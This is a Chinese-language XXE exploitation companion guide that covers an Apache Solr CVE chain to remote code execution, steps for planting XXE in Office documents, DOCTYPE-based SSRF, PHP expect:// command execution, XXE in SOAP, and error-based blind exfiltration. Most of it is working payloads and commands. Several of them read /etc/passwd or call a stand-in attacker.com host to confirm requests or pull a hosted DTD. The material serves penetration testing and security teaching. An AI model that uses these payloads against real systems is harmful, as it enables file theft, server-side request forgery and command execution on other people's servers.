# XXE — 扩展场景与真实案例

> [SKILL.md](./SKILL.md) 的配套文档。包含额外的 CVE 案例研究与利用技术。
## 1. CVE 案例：Apache Solr XXE + RCE（CVE-2017-12629）

Apache Solr 的 Config API 接受启用了外部实体处理的 XML，而 Velocity Response Writer 允许模板注入：

**XXE 文件读取**：
```
GET /solr/CORE/select?q=xxx&wt=xml&defType=edismax&echoParams=all&fl=id,name&sort=${jndi:ldap://attacker/x}
```

**XXE + RCE 组合链**：
1. 用 XXE 读取 Solr 配置并识别可用的 core
2. 用 Config API 注册一个带 `solr.resource.loader.enabled=true` 的新 VelocityResponseWriter
3. 用 `Runtime.exec()` 执行 Velocity 模板
## 2. Office 文档 XXE — 分步操作

OOXML 文件（`.docx`、`.xlsx`、`.pptx`）是包含 XML 的 ZIP 归档：

```bash
# 步骤 1：创建一个合法的 .docx
# 步骤 2：解包
mkdir extracted && cd extracted
unzip ../document.docx

# 步骤 3：向 word/document.xml 注入 XXE
# 在 <?xml version="1.0"...?> 之后添加：
# <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
# 然后把某个文本元素替换为 &xxe;

# 步骤 4：也试试 [Content_Types].xml：
# <!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://attacker.com/notify">]>

# 步骤 5：重新打包
zip -r ../malicious.docx .

# 步骤 6：上传到目标应用
# 如果应用解析该 XML → XXE 触发
```

**常见目标**：文档预览、导入功能、文件转换服务。
## 3. 基于 DOCTYPE 的 SSRF

即使应用不回显实体值，带 `PUBLIC` 或 `SYSTEM` 的 `DOCTYPE` 也会触发 HTTP 请求：

```xml
<!DOCTYPE foo PUBLIC "-//attacker//DTD//EN" "http://attacker.com/notify">
<root>normal content</root>
```

XML 解析器会从 `attacker.com` 获取 DTD —— 即使没有实体回显也能确认 SSRF。
## 4. 通过 XXE 使用 PHP expect:// 协议

当 PHP 的 `expect` 扩展已安装时：

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]>
<root>&xxe;</root>
```

`expect://` 封装器会执行该命令并返回输出。少见，但一旦可用则破坏力极大。

**检查可用性**：`phpinfo()` → 在已加载扩展中查找 "expect"。
## 5. SOAP Web 服务中的 XXE

SOAP 端点按设计就要解析 XML —— 始终要测试 XXE：

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <getUser><id>&xxe;</id></getUser>
  </soap:Body>
</soap:Envelope>
```

同时也要测试 `SOAPAction` 头与 WSDL 导入端点。
## 6. 通过错误消息的盲注 XXE

当 OOB HTTP 外带被阻断时，使用基于报错的外带方式：

```xml
<!-- 托管在 attacker.com/error.dtd： -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

解析器会尝试打开 `file:///nonexistent/root:x:0:0:...` → 错误消息中即包含文件内容。
